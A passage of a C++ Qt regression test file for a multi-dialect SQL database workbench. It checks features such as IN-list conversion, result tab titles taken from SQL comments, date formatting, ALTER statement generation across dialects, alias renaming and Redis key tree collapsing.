        missing.database = dir.filePath(QStringLiteral("does_not_exist_12345.sqlite"));
        QVERIFY_THROWS_EXCEPTION(std::runtime_error, quesail::connectDatabase(missing));
    }

    // Bug #16621: ResultModel exposes searchable raw column names via headerData(Qt::UserRole)
    {
        ResultModel model;
        quesail::QueryResult qr;
        qr.columns = {QStringLiteral("cust_id"), QStringLiteral("order_total")};
        qr.rows = {{1, QStringLiteral("99.50")}};
        model.setResult(qr);
        model.setColumnComments({QStringLiteral("客户编号"), QStringLiteral("订单总额")});
        QCOMPARE(model.headerData(0, Qt::Horizontal, Qt::UserRole).toString(), QStringLiteral("cust_id"));
        QCOMPARE(model.headerData(1, Qt::Horizontal, Qt::UserRole).toString(), QStringLiteral("order_total"));
    }
}

void WorkbenchRegressionTest::testSprintKInListCommentTabsDmyDateAndFailedSqlExport() {
    // 1. Delimited text to SQL IN list conversion (#16831)
    {
        QCOMPARE(quesail::formatDelimitedTextAsInList(QStringLiteral("101, 102\n103\tO'Hare"), true),
                 QStringLiteral("('101', '102', '103', 'O''Hare')"));
        QCOMPARE(quesail::formatDelimitedTextAsInList(QStringLiteral("101，102;-4.5;abc"), false),
                 QStringLiteral("(101, 102, -4.5, 'abc')"));
        QCOMPARE(quesail::formatDelimitedTextAsInList(QStringLiteral(" , , \n\t "), true), QString());

        SqlEditor editor;
        editor.setPlainText(QStringLiteral("WHERE id IN alpha,beta,gamma"));
        QTextCursor cur = editor.textCursor();
        cur.setPosition(12);
        cur.setPosition(28, QTextCursor::KeepAnchor);
        editor.setTextCursor(cur);
        QVERIFY(editor.convertSelectionToInList(true));
        QCOMPARE(editor.toPlainText(), QStringLiteral("WHERE id IN ('alpha', 'beta', 'gamma')"));
    }

    // 2. Leading SQL comment tab naming & preservation on rerun/refresh (#16715, #16824)
    {
        QCOMPARE(quesail::extractLeadingSqlCommentTitle(QStringLiteral("-- 工单头表\nSELECT * FROM wo")),
                 QStringLiteral("工单头表"));
        QCOMPARE(quesail::extractLeadingSqlCommentTitle(QStringLiteral("#测试\nSELECT 1;")),
                 QStringLiteral("测试"));
        QCOMPARE(quesail::extractLeadingSqlCommentTitle(QStringLiteral("-- ========\n/* 今日订单 */\nSELECT 1")),
                 QStringLiteral("今日订单"));
        QVERIFY(quesail::extractLeadingSqlCommentTitle(QStringLiteral("SELECT 1")).isEmpty());

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString dbPath = dir.filePath(QStringLiteral("comment_tabs.sqlite"));
        {
            QFile f(dbPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
        }
        quesail::ConnectionProfile sqlite;
        sqlite.id = QStringLiteral("sprint-k-tabs");
        sqlite.driver = quesail::DatabaseKind::SQLite;
        sqlite.database = dbPath;

        quesail::QueryService service;
        QSignalSpy querySpy(&service, &quesail::QueryService::completed);
        QVERIFY(service.run(
            sqlite,
            QStringLiteral("-- 工单头表\nSELECT 1 AS a;\n/* 测试 */\nSELECT 2 AS b;"),
            quesail::QueryLimits{},
            quesail::QueryExecutionOptions{}));
        QVERIFY(querySpy.wait(5000));
        const auto outcome = querySpy.takeFirst().at(0).value<quesail::QueryOutcome>();
        QVERIFY2(outcome.result.error.isEmpty(), qPrintable(outcome.result.error));
        QCOMPARE(outcome.results.size(), 2);
        QCOMPARE(outcome.results.at(0).title, QStringLiteral("工单头表"));
        QCOMPARE(outcome.results.at(1).title, QStringLiteral("测试"));

        QueryPane pane({sqlite}, quesail::WorkspaceTabKind::Query);
        pane.showResults(outcome);
        QCOMPARE(pane.resultTabs->tabText(pane.resultTabIndex(pane.table)), QStringLiteral("工单头表"));
        QVERIFY(pane.resultTabs->count() >= 3);
        bool foundSecond = false;
        for (int i = 0; i < pane.resultTabs->count(); ++i) {
            if (pane.resultTabs->tabText(i) == QStringLiteral("测试"))
                foundSecond = true;
        }
        QVERIFY(foundSecond);

        // Simulate a manual rename and ensure subsequent refresh preserves custom title
        pane.customPrimaryResultTitle_ = QStringLiteral("核心工单");
        pane.showResults(outcome);
        QCOMPARE(pane.resultTabs->tabText(pane.resultTabIndex(pane.table)), QStringLiteral("核心工单"));
        pane.discardCachedResults();
        QVERIFY(pane.customPrimaryResultTitle_.isEmpty());
    }

    // 3. DD/MM/YYYY date and datetime display formats (#16778)
    {
        const QDate sampleDate(2026, 12, 13);
        const QDateTime sampleDt(sampleDate, QTime(15, 4, 5));
        QCOMPARE(ResultModel::formatDateDmyValue(sampleDate, ResultModel::ColumnDisplayFormat::DateDmy),
                 std::optional<QString>(QStringLiteral("13/12/2026")));
        QCOMPARE(ResultModel::formatDateDmyValue(sampleDt, ResultModel::ColumnDisplayFormat::DateTimeDmy),
                 std::optional<QString>(QStringLiteral("13/12/2026 15:04:05")));
        QCOMPARE(ResultModel::formatDateDmyValue(QStringLiteral("2026-01-09T08:30:00Z"),
                                                 ResultModel::ColumnDisplayFormat::DateTimeDmy),
                 std::optional<QString>(QStringLiteral("09/01/2026 08:30:00")));
        QCOMPARE(ResultModel::formatDateDmyValue(QStringLiteral("not-a-date"),
                                                 ResultModel::ColumnDisplayFormat::DateDmy),
                 std::nullopt);

        ResultModel model;
        quesail::QueryResult qr;
        qr.columns = {QStringLiteral("created_at")};
        qr.rows = {{QStringLiteral("2026-12-13 15:04:05")}};
        model.setResult(qr);
        model.setColumnFormat(0, ResultModel::ColumnDisplayFormat::DateDmy);
        QCOMPARE(model.data(model.index(0, 0), Qt::DisplayRole).toString(), QStringLiteral("13/12/2026"));
        QVERIFY(model.data(model.index(0, 0), Qt::ToolTipRole).toString().contains(QStringLiteral("原始值:")));
        model.setColumnFormat(0, ResultModel::ColumnDisplayFormat::DateTimeDmy);
        QCOMPARE(model.data(model.index(0, 0), Qt::DisplayRole).toString(), QStringLiteral("13/12/2026 15:04:05"));
    }

    // 4. Failed SQL export with error comments and execution timestamps (#16631, #12292)
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString dbPath = dir.filePath(QStringLiteral("sql_task_fail.sqlite"));
        {
            QFile f(dbPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
        }
        const QString sqlPath = dir.filePath(QStringLiteral("mixed.sql"));
        {
            QFile f(sqlPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("CREATE TABLE t_ok (id INTEGER PRIMARY KEY);\n"
                    "INSERT INTO missing_table VALUES (1);\n"
                    "INSERT INTO t_ok VALUES (7);\n");
        }

        quesail::ConnectionProfile sqlite;
        sqlite.id = QStringLiteral("sprint-k-sqltask");
        sqlite.driver = quesail::DatabaseKind::SQLite;
        sqlite.database = dbPath;

        quesail::SqlFileTask taskReq;
        taskReq.files = {sqlPath};
        taskReq.continueOnError = true;
        const auto res = quesail::executeSqlFileTask(sqlite, taskReq, {quesail::cancellation(), {}});
        QVERIFY(res.detail.contains(QStringLiteral("执行 3 条，成功 2 条，错误 1 项")));
        QVERIFY(res.detail.contains(QStringLiteral("开始时间：")));
        QVERIFY(res.detail.contains(QStringLiteral("结束时间：")));
        QVERIFY(res.failedSqlExport.contains(QStringLiteral("-- 文件: mixed.sql (第 2 行)")));
        QVERIFY(res.failedSqlExport.contains(QStringLiteral("-- 错误:")));
        QVERIFY(res.failedSqlExport.contains(QStringLiteral("INSERT INTO missing_table VALUES (1);")));
    }
}

void WorkbenchRegressionTest::testSprintKBugRegressions() {
    // Bug #16758: ResultModel sort never duplicates same column & readDataPage rejects duplicate ORDER BY
    {
        ResultModel model;
        quesail::QueryResult qr;
        qr.columns = {QStringLiteral("id"), QStringLiteral("name")};
        qr.rows = {{2, QStringLiteral("b")}, {1, QStringLiteral("a")}};
        model.setResult(qr);
        model.setSortColumn(0, Qt::AscendingOrder, true);
        model.setSortColumn(0, Qt::DescendingOrder, true);
        QCOMPARE(model.sortColumns().size(), 1);
        QCOMPARE(model.sortColumns().first().order, Qt::DescendingOrder);

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString dbPath = dir.filePath(QStringLiteral("sort_dup.sqlite"));
        {
            QFile f(dbPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
        }
        quesail::ConnectionProfile sqlite;
        sqlite.id = QStringLiteral("sprint-k-sort");
        sqlite.driver = quesail::DatabaseKind::SQLite;
        sqlite.database = dbPath;
        {
            auto db = quesail::connectDatabase(sqlite);
            const auto created = db->executeDefinition(QStringLiteral("CREATE TABLE items (id INTEGER PRIMARY KEY)"),
                                                       {}, quesail::cancellation());
            QVERIFY(created.error.isEmpty());
        }
        quesail::DataPageRequest req;
        req.node.kind = QStringLiteral("table");
        req.node.object = req.node.name = QStringLiteral("items");
        req.order = {{QStringLiteral("id"), false}, {QStringLiteral("id"), true}};
        const auto page = quesail::readDataPage(sqlite, req, quesail::cancellation());
        QVERIFY(page.error.contains(QStringLiteral("同一字段只能参加一次排序")));
    }

    // Bug #16581: Schema compare sync SQL preserves balanced DEFAULT '' without dropping closing quote
    {
        quesail::TableDefinition src;
        src.node.kind = QStringLiteral("table");
        src.node.schema = QStringLiteral("app");
        src.node.name = src.node.object = QStringLiteral("erp_auto_outbound");
        src.exists = true;
        src.detailsLoaded = true;
        quesail::TableColumn c;
        c.name = c.originalName = QStringLiteral("product_name");
        c.type = QStringLiteral("varchar(255)");
        c.nullable = false;
        c.defaultExpression = QStringLiteral("''");
        c.comment = QStringLiteral("产品名称");
        src.columns = {c};

        quesail::er::Project sp, tp;
        sp.driver = quesail::DatabaseKind::MySQL;
        tp.driver = quesail::DatabaseKind::MySQL;
        sp.add(src);
        quesail::TableDefinition dst = src;
        dst.columns[0].type = QStringLiteral("varchar(128)");
        dst.columns[0].nullable = true;
        dst.columns[0].defaultExpression.clear();
        tp.add(dst);
        const auto cmp = quesail::compareSchemaProjects(sp, tp);
        quesail::ConnectionProfile mysql;
        mysql.driver = quesail::DatabaseKind::MySQL;
        const QStringList ddl = quesail::generateSchemaSyncSql(mysql, cmp, {QStringLiteral("erp_auto_outbound")});
        const QString joined = ddl.join(QLatin1Char('\n'));
        QVERIFY(joined.contains(QStringLiteral("DEFAULT ''")));
        QVERIFY(!joined.contains(QStringLiteral("DEFAULT ' COMMENT")));
    }

    // Bug #16527: Numeric filter (> 1) strictly excludes negative numbers and values <= 1
    {
        quesail::QueryResult qr;
        qr.columns = {QStringLiteral("score")};
        qr.columnTypes = {QStringLiteral("BIGINT")};
        qr.rows = {{-100}, {-1}, {0}, {1}, {2}, {100}};
        const QVector<int> matched = quesail::filterCachedResult(
            qr, quesail::DatabaseKind::SQLite, QStringLiteral("score > 1"), quesail::cancellation());
        QCOMPARE(matched, QVector<int>({4, 5}));
    }
}

void WorkbenchRegressionTest::testSprintLSourceSaveAlterCopyTabPrefixPlanColorAndF12() {
    // 1. SourcePane "保存到本地" SQL export & package body naming (#16586)
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        quesail::ConnectionProfile oracle;
        oracle.driver = quesail::DatabaseKind::Oracle;
        quesail::CatalogNode pkgBody;
        pkgBody.kind = QStringLiteral("packageBody");
        pkgBody.schema = QStringLiteral("HR");
        pkgBody.name = pkgBody.object = QStringLiteral("PKG_UTIL");
        QCOMPARE(SourcePane::suggestedLocalSqlFilename(pkgBody), QStringLiteral("HR_PKG_UTIL_body.sql"));

        SourcePane srcPane(oracle, pkgBody, false);
        const QString bodySql = QStringLiteral("CREATE OR REPLACE PACKAGE BODY hr.pkg_util AS\nBEGIN\n  NULL;\nEND;\n");
        srcPane.editor->setPlainText(bodySql);
        const QString outPath = dir.filePath(SourcePane::suggestedLocalSqlFilename(pkgBody));
        QVERIFY(srcPane.saveSourceToLocalFile(outPath));
        QFile f(outPath);
        QVERIFY(f.open(QIODevice::ReadOnly));
        QCOMPARE(QString::fromUtf8(f.readAll()), bodySql);
    }

    // 2. TablePane multi-column "复制为 SQL ALTER" across dialects (#16802)
    {
        quesail::CatalogNode tbl;
        tbl.kind = QStringLiteral("table");
        tbl.schema = QStringLiteral("sales");
        tbl.name = tbl.object = QStringLiteral("orders");

        quesail::TableColumn c1;
        c1.name = c1.originalName = QStringLiteral("status");
        c1.type = QStringLiteral("varchar(32)");
        c1.nullable = false;
        c1.defaultExpression = QStringLiteral("'NEW'");
        c1.comment = QStringLiteral("订单状态");

        quesail::TableColumn c2;
        c2.name = c2.originalName = QStringLiteral("remark");
        c2.type = QStringLiteral("varchar(255)");
        c2.nullable = true;

        const QVector<quesail::TableColumn> cols{c1, c2};

        const QString obSql = TablePane::buildColumnsAlterSql(quesail::DatabaseKind::OceanBase, tbl, cols);
        QVERIFY(obSql.contains(QStringLiteral("ALTER TABLE `sales`.`orders` MODIFY COLUMN `status` varchar(32) NOT NULL DEFAULT 'NEW' COMMENT '订单状态';")));
        QVERIFY(obSql.contains(QStringLiteral("ALTER TABLE `sales`.`orders` MODIFY COLUMN `remark` varchar(255) NULL;")));

        const QString oraSql = TablePane::buildColumnsAlterSql(quesail::DatabaseKind::Oracle, tbl, cols);
        QVERIFY(oraSql.contains(QStringLiteral("ALTER TABLE \"sales\".\"orders\" MODIFY (\"status\" varchar(32) DEFAULT 'NEW' NOT NULL);")));
        QVERIFY(oraSql.contains(QStringLiteral("ALTER TABLE \"sales\".\"orders\" MODIFY (\"remark\" varchar(255) NULL);")));

        const QString pgSql = TablePane::buildColumnsAlterSql(quesail::DatabaseKind::PostgreSQL, tbl, cols);
        QVERIFY(pgSql.contains(QStringLiteral("ALTER COLUMN \"status\" TYPE varchar(32)")));
        QVERIFY(pgSql.contains(QStringLiteral("ALTER COLUMN \"remark\" TYPE varchar(255)")));

        const QString msSql = TablePane::buildColumnsAlterSql(quesail::DatabaseKind::SQLServer, tbl, cols);
        QVERIFY(msSql.contains(QStringLiteral("ALTER TABLE [sales].[orders] ALTER COLUMN [status] varchar(32) NOT NULL;")));
        QVERIFY(msSql.contains(QStringLiteral("ALTER TABLE [sales].[orders] ALTER COLUMN [remark] varchar(255) NULL;")));
    }

    // 3. WorkspaceTabs connection name prefix toggle & anti-double-prefixing (#16641)
    {
        QCOMPARE(quesail::ui::WorkspaceTabs::formatTabTitleWithConnectionPrefix(
                     QStringLiteral("orders"), QStringLiteral("ProdDB"), true),
                 QStringLiteral("ProdDB · orders"));
        QCOMPARE(quesail::ui::WorkspaceTabs::formatTabTitleWithConnectionPrefix(
                     QStringLiteral("ProdDB · orders"), QStringLiteral("ProdDB"), true),
                 QStringLiteral("ProdDB · orders"));
        QCOMPARE(quesail::ui::WorkspaceTabs::formatTabTitleWithConnectionPrefix(
                     QStringLiteral("orders"), QStringLiteral("ProdDB"), false),
                 QStringLiteral("orders"));

        quesail::ui::WorkspaceTabs tabs;
        tabs.setConnectionNameResolver([](const QWidget *) { return QStringLiteral("TestEnv"); });
        auto *pane = new QWidget;
        const int idx = tabs.insertWorkspace(pane, QIcon(), QStringLiteral("users"));
        QCOMPARE(tabs.tabText(idx), QStringLiteral("users"));

        WorkspaceTabSettings settings;
        settings.showConnectionPrefix = true;
        tabs.applyPreferences(settings);
        QCOMPARE(tabs.tabText(idx), QStringLiteral("TestEnv · users"));

        settings.showConnectionPrefix = false;
        tabs.applyPreferences(settings);
        QCOMPARE(tabs.tabText(idx), QStringLiteral("users"));
    }

    // 4. EstimatedPlanView operator severity & cost semantic color coding (#16635)
    {
        quesail::EstimatedPlanNode fullScan;
        fullScan.operation = QStringLiteral("TABLE ACCESS");
        fullScan.properties.insert(QStringLiteral("Options"), QStringLiteral("FULL"));
        fullScan.totalCost = 950.0;
        QCOMPARE(EstimatedPlanView::classifyPlanNode(fullScan, 1000.0),
                 EstimatedPlanView::PlanNodeSeverity::Danger);

        quesail::EstimatedPlanNode hashJoin;
        hashJoin.operation = QStringLiteral("HASH JOIN");
        hashJoin.totalCost = 420.0;
        QCOMPARE(EstimatedPlanView::classifyPlanNode(hashJoin, 1000.0),
                 EstimatedPlanView::PlanNodeSeverity::Warning);

        quesail::EstimatedPlanNode indexScan;
        indexScan.operation = QStringLiteral("INDEX UNIQUE SCAN");
        indexScan.totalCost = 2.0;
        QCOMPARE(EstimatedPlanView::classifyPlanNode(indexScan, 1000.0),
                 EstimatedPlanView::PlanNodeSeverity::Good);

        QVERIFY(EstimatedPlanView::severityForeground(EstimatedPlanView::PlanNodeSeverity::Danger, false).isValid());
        QVERIFY(EstimatedPlanView::severityBackground(EstimatedPlanView::PlanNodeSeverity::Good, true).isValid());

        quesail::EstimatedPlan plan;
        plan.driver = quesail::DatabaseKind::Oracle;
        plan.complete = true;
        fullScan.children = {1};
        plan.nodes = {fullScan, indexScan};
        plan.roots = {0};
        EstimatedPlanView planView;
        planView.setPlan(plan);
        QVERIFY(planView.findChild<QWidget *>(QStringLiteral("estimatedPlanTree")) != nullptr);
    }

    // 5. SqlEditor F12 shortcut jumps to selected/cursor object definition (#16587)
    {
        SqlEditor editor;
        editor.setPlainText(QStringLiteral("SELECT * FROM hr.employees WHERE id = 1;"));
        QSignalSpy navSpy(&editor, &SqlEditor::objectNavigationRequested);
        QTextCursor cur = editor.textCursor();
        cur.setPosition(14);
        cur.setPosition(26, QTextCursor::KeepAnchor);
        editor.setTextCursor(cur);
        QVERIFY(editor.triggerDefinitionJump());
        QCOMPARE(navSpy.count(), 1);
        QCOMPARE(navSpy.at(0).at(0).toString(), QStringLiteral("hr"));
        QCOMPARE(navSpy.at(0).at(1).toString(), QStringLiteral("employees"));
        QCOMPARE(navSpy.at(0).at(2).toBool(), true);
    }
}

void WorkbenchRegressionTest::testSprintLBugRegressions() {
    // Bug #16806: Oracle sequence context actions include DropSource (and PostgreSQL includes DropCascade)
    {
        const auto oracleActions = quesail::baseNodeActions(
            QStringLiteral("sequence"), false, quesail::DatabaseKind::Oracle);
        QVERIFY(oracleActions.contains(quesail::NodeAction::DropSource));
        QVERIFY(oracleActions.contains(quesail::NodeAction::RenameObject));
        const auto pgActions = quesail::baseNodeActions(
            QStringLiteral("sequence"), false, quesail::DatabaseKind::PostgreSQL);
        QVERIFY(pgActions.contains(quesail::NodeAction::DropSource));
        QVERIFY(pgActions.contains(quesail::NodeAction::DropCascade));
    }

    // Bug #16690: Oracle case-insensitive identifier matching in cached query filtering and ResultModel
    {
        quesail::QueryResult qr;
        qr.columns = {QStringLiteral("COLUMN1"), QStringLiteral("AMOUNT")};
        qr.columnTypes = {QStringLiteral("VARCHAR2"), QStringLiteral("NUMBER")};
        qr.rows = {{QStringLiteral("alpha"), 10}, {QStringLiteral("beta"), 25}};
        const QVector<int> matched = quesail::filterCachedResult(
            qr, quesail::DatabaseKind::Oracle, QStringLiteral("column1 = 'alpha'"), quesail::cancellation());
        QCOMPARE(matched, QVector<int>({0}));

        ResultModel model;
        model.setResult(qr);
        model.setFilter(ResultModel::Filter{0, ResultModel::FilterOperator::Equals, QStringLiteral("ALPHA")});
        QCOMPARE(model.rowCount(), 1);
        QCOMPARE(model.data(model.index(0, 1), Qt::UserRole).toInt(), 10);
    }

    // Bug #16625: TDengine SQL INTERVAL(1m) time-window query splits & formats cleanly
    {
        const std::string tdSql =
            "SELECT _wstart AS rpt_ts, device_code, field_key, AVG(double_value) AS avg_d "
            "FROM rpasys_iot.device_realtime "
            "WHERE device_code = 'test' "
            "INTERVAL(1m) GROUP BY device_code, field_key;";
        const auto stmts = quesail::sql::splitStatements(tdSql, quesail::sql::Dialect::Tdengine);
        QCOMPARE(stmts.size(), std::size_t(1));
        const auto profile = quesail::compilerProfileFor(quesail::DatabaseKind::Tdengine, {});
        QVERIFY(profile.has_value());
        quesail::sql::compiler::FormatOptions fmtOpts;
        fmtOpts.language.extension = profile->extension;
        const auto formatted = quesail::sql::compiler::formatSql(profile->dialect, tdSql, {}, fmtOpts);
        QVERIFY(formatted.ok());
        QVERIFY(!formatted.sql.empty());
    }
}

void WorkbenchRegressionTest::testSprintMNavSearchAliasRenameDiffHtmlAndRedisCollapse() {
    // 1. NavigationPane current-DB search scope (#16648) & exact object match (#13845)
    {
        NavigationPane::SearchScope scope;
        scope.profileId = QStringLiteral("prod-pg");
        scope.database = QStringLiteral("analytics");
        scope.schema = QStringLiteral("public");

        quesail::CachedObjectName inScope{QStringLiteral("analytics"), QStringLiteral("public"),
                                          QStringLiteral("table"), QStringLiteral("ods_x"), {}, {}, {}};
        quesail::CachedObjectName otherDb{QStringLiteral("staging"), QStringLiteral("public"),
                                        QStringLiteral("table"), QStringLiteral("ods_x"), {}, {}, {}};
        quesail::CachedObjectName otherConn = inScope;
        QVERIFY(NavigationPane::matchesSearchScope(QStringLiteral("prod-pg"), inScope, scope));
        QVERIFY(!NavigationPane::matchesSearchScope(QStringLiteral("prod-pg"), otherDb, scope));
        QVERIFY(!NavigationPane::matchesSearchScope(QStringLiteral("dev-pg"), otherConn, scope));
        QVERIFY(NavigationPane::matchesSearchScope(QStringLiteral("dev-pg"), otherConn, {}));

        QVERIFY(NavigationPane::matchesExactObjectName(QStringLiteral("ods_x"), QStringLiteral("ODS_X")));
        QVERIFY(NavigationPane::matchesExactObjectName(QStringLiteral("ods_x"), QStringLiteral("=ods_x")));
        QVERIFY(!NavigationPane::matchesExactObjectName(QStringLiteral("ods_x_2022_12"), QStringLiteral("ods_x")));
        QVERIFY(!NavigationPane::matchesExactObjectName(QStringLiteral("ods_x_2022_12"), QStringLiteral("=ods_x")));
    }

    // 2. Shift+F6 table alias rename scoped strictly to current statement & qualifiers (#16790)
    {
        const QString script = QStringLiteral(
            "SELECT t.id, 't.id', o.t FROM orders t JOIN items o ON t.id = o.order_id;\n"
            "SELECT t.id FROM other t;");
        const int posOnAlias = script.indexOf(QStringLiteral("t.id"));
        const auto res = quesail::renameSqlAliasInStatement(
            script, posOnAlias, QStringLiteral("ord"), quesail::sql::Dialect::MySQL);
        QVERIFY(res.valid);
        QCOMPARE(res.oldAlias, QStringLiteral("t"));
        QCOMPARE(res.replacements, 3);
        QVERIFY(res.rewrittenSql.contains(
            QStringLiteral("SELECT ord.id, 't.id', o.t FROM orders ord JOIN items o ON ord.id = o.order_id;")));
        QVERIFY(res.rewrittenSql.contains(QStringLiteral("SELECT t.id FROM other t;")));

        SqlEditor editor;
        editor.setPlainText(script);
        QTextCursor cur = editor.textCursor();
        cur.setPosition(posOnAlias);
        editor.setTextCursor(cur);
        QVERIFY(editor.renameSqlAliasAtCursor(QStringLiteral("ord_alias")));
        QVERIFY(editor.toPlainText().contains(QStringLiteral("FROM orders ord_alias")));
        QVERIFY(editor.toPlainText().contains(QStringLiteral("SELECT t.id FROM other t;")));
    }

    // 3. SourcePane modified & added line highlights (#16654)
    {
        const QString base = QStringLiteral("CREATE PROCEDURE p()\nBEGIN\n  SELECT 1;\nEND");
        const QString changed = QStringLiteral("CREATE PROCEDURE p()\nBEGIN\n  SELECT 2;\n  SELECT 3;\nEND");
        QVERIFY(SourcePane::computeModifiedLineHighlights(base, base, false).isEmpty());
        const auto marks = SourcePane::computeModifiedLineHighlights(base, changed, false);
        QCOMPARE(marks.size(), 2);
        QCOMPARE(marks.at(0).first, 2);
        QCOMPARE(marks.at(1).first, 3);
        QVERIFY(marks.at(0).second != marks.at(1).second);
    }

    // 4. CellInspectorDrawer HTML offline preview & file export (#16780)
    {
        const QByteArray htmlBytes("<!DOCTYPE html><html><body><h1>Hi</h1></body></html>");
        QVERIFY(quesail::ui::CellInspectorDrawer::extractHtmlPreview(htmlBytes).has_value());
        QVERIFY(!quesail::ui::CellInspectorDrawer::extractHtmlPreview(QStringLiteral("plain text 123")).has_value());

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        quesail::ui::CellInspectorDrawer drawer;
        drawer.inspectRow({QStringLiteral("report_html")}, {htmlBytes}, 0);
        QVERIFY(drawer.hasHtmlPreview());
        const QString outHtml = dir.filePath(QStringLiteral("report.html"));
        QVERIFY(drawer.exportCurrentValueToFile(outHtml));
        QFile f(outHtml);
        QVERIFY(f.open(QIODevice::ReadOnly));
        QCOMPARE(f.readAll(), htmlBytes);
    }

    // 5. Redis key tree single-child group collapsing (#16862)
    {
        QTreeWidget tree;
        constexpr int kPrefixRole = Qt::UserRole + 1;
        auto *a = new QTreeWidgetItem(&tree);
        a->setText(0, QStringLiteral("a:"));
        a->setData(0, kPrefixRole, QByteArray("a:"));
        a->setData(0, Qt::UserRole + 2, 1);

        auto *b = new QTreeWidgetItem(a);
        b->setText(0, QStringLiteral("b:"));
        b->setData(0, kPrefixRole, QByteArray("a:b:"));
        b->setData(0, Qt::UserRole + 2, 1);

        auto *c = new QTreeWidgetItem(b);
        c->setText(0, QStringLiteral("c:"));
        c->setData(0, kPrefixRole, QByteArray("a:b:c:"));
        c->setData(0, Qt::UserRole + 2, 1);

        auto *leaf = new QTreeWidgetItem(c);
        leaf->setText(0, QStringLiteral("leaf"));

        // Branching sibling tree x -> (y, z) must remain uncollapsed
        auto *x = new QTreeWidgetItem(&tree);
        x->setText(0, QStringLiteral("x:"));
        x->setData(0, kPrefixRole, QByteArray("x:"));
        auto *y = new QTreeWidgetItem(x);
        y->setText(0, QStringLiteral("y:"));
        y->setData(0, kPrefixRole, QByteArray("x:y:"));
        auto *z = new QTreeWidgetItem(x);
        z->setText(0, QStringLiteral("z:"));
        z->setData(0, kPrefixRole, QByteArray("x:z:"));

        QHash<QByteArray, QTreeWidgetItem *> groups;
        groups.insert("a:", a);
        groups.insert("a:b:", b);
        groups.insert("a:b:c:", c);
        groups.insert("x:", x);
        groups.insert("x:y:", y);
        groups.insert("x:z:", z);

        RedisBrowserPane::collapseSingleChildGroups(&tree, &groups);
        QCOMPARE(a->text(0), QStringLiteral("a:b:c:"));
        QCOMPARE(a->data(0, kPrefixRole).toByteArray(), QByteArray("a:b:c:"));
        QCOMPARE(a->childCount(), 1);
        QCOMPARE(a->child(0), leaf);
        QCOMPARE(groups.value("a:b:c:"), a);
        QVERIFY(!groups.contains("a:"));
        QVERIFY(!groups.contains("a:b:"));
        QCOMPARE(x->text(0), QStringLiteral("x:"));
        QCOMPARE(x->childCount(), 2);
    }
}

void WorkbenchRegressionTest::testSprintMBugRegressions() {
    // Bug #16511: DuckDB applyQuerySchema switches active catalog.schema cleanly
    {
        struct DuckDbSchemaSpy final : quesail::Database {
            QStringList executed;
            QStringList tables() override { return {}; }
            QString serverVersion() override { return {}; }
            quesail::QueryResult execute(const QString &sql, quesail::QueryLimits, const quesail::Cancellation &) override {
                executed << sql;
                quesail::QueryResult r;
                if (sql == QLatin1String("SELECT current_database()")) {
                    r.columns = {QStringLiteral("current_database()")};
                    r.rows = {{QStringLiteral("warehouse")}};
                }
                return r;
            }
        } spyDb;
        quesail::ConnectionProfile duck;
        duck.id = QStringLiteral("sprint-m-duck");
        duck.driver = quesail::DatabaseKind::DuckDb;
        duck.database = QStringLiteral("warehouse.duckdb");
        quesail::applyQuerySchema(spyDb, duck, QStringLiteral("analytics"), quesail::cancellation());
        QVERIFY(spyDb.executed.contains(QStringLiteral("SELECT current_database()")));
        QCOMPARE(spyDb.executed.last(), QStringLiteral("USE \"warehouse\".\"analytics\""));
    }

    // Bug #16627: CellInspectorDrawer maintains bounded sizeHint on huge single-line cell payloads
    {
        quesail::ui::CellInspectorDrawer drawer;
        const QString huge(512 * 1024, QLatin1Char('A'));
        drawer.inspectRow({QStringLiteral("huge_col")}, {huge}, 0);
        const QSize hint = drawer.sizeHint();
        QVERIFY(hint.width() <= 600);
        QVERIFY(hint.height() <= 600);
    }

    // Bug #16698: Table CREATE SQL generation produces deterministic independent DDL without shared flag coupling
    {
        quesail::ConnectionProfile mysql;
        mysql.driver = quesail::DatabaseKind::MySQL;
        quesail::TableDefinition tbl;
        tbl.node.kind = QStringLiteral("table");
        tbl.node.database = QStringLiteral("app");
        tbl.node.name = tbl.node.object = QStringLiteral("events");
        quesail::TableColumn c;
        c.name = QStringLiteral("id");
        c.type = QStringLiteral("bigint");
        c.nullable = false;
        c.primaryKey = 1;
        tbl.columns = {c};
        const QString sql1 = quesail::createTableSql(mysql, tbl);
        const QString sql2 = quesail::createTableSql(mysql, tbl);
        QCOMPARE(sql1, sql2);
        QVERIFY(sql1.contains(QStringLiteral("CREATE TABLE")));
    }
}

void WorkbenchRegressionTest::testSprintNFilterDefaultsInlineCommentsDdlModeHighlightAndDiff() {
    struct SettingsRestorer {
        const QVariant savedFilter = QSettings().value(QStringLiteral("dataPane/defaultFilterOperator"));
        const QVariant savedInlineComments = QSettings().value(QStringLiteral("tablePane/inlineColumnComments"));
        const QVariant savedDdlMode = QSettings().value(QStringLiteral("sqlPreview/defaultDisplayMode"));
        ~SettingsRestorer() {
            auto restore = [](const QString &key, const QVariant &val) {
                if (val.isValid())
                    QSettings().setValue(key, val);
                else
                    QSettings().remove(key);
            };
            restore(QStringLiteral("dataPane/defaultFilterOperator"), savedFilter);
            restore(QStringLiteral("tablePane/inlineColumnComments"), savedInlineComments);
            restore(QStringLiteral("sqlPreview/defaultDisplayMode"), savedDdlMode);
        }
    } settingsGuard;

    // 1. DataPane default filter operator persistence & cell-to-filter-bar linkage (#16805, #16844)
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        quesail::ConnectionProfile sqlite;
        sqlite.id = QStringLiteral("sprint-n-filter-sqlite");
        sqlite.name = QStringLiteral("SprintNFilter");
        sqlite.driver = quesail::DatabaseKind::SQLite;
        sqlite.database = dir.filePath(QStringLiteral("filter.sqlite"));
        {
            QFile f(sqlite.database);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.close();
        }
        {
            auto db = quesail::connectDatabase(sqlite);
            QVERIFY(db->executeDefinition(
                QStringLiteral("CREATE TABLE items (id INTEGER PRIMARY KEY, name TEXT);"),
                {}, quesail::cancellation()).error.isEmpty());
            QVERIFY(db->executeDefinition(
                QStringLiteral("INSERT INTO items VALUES (1, 'alpha-one');"),
                {}, quesail::cancellation()).error.isEmpty());
        }

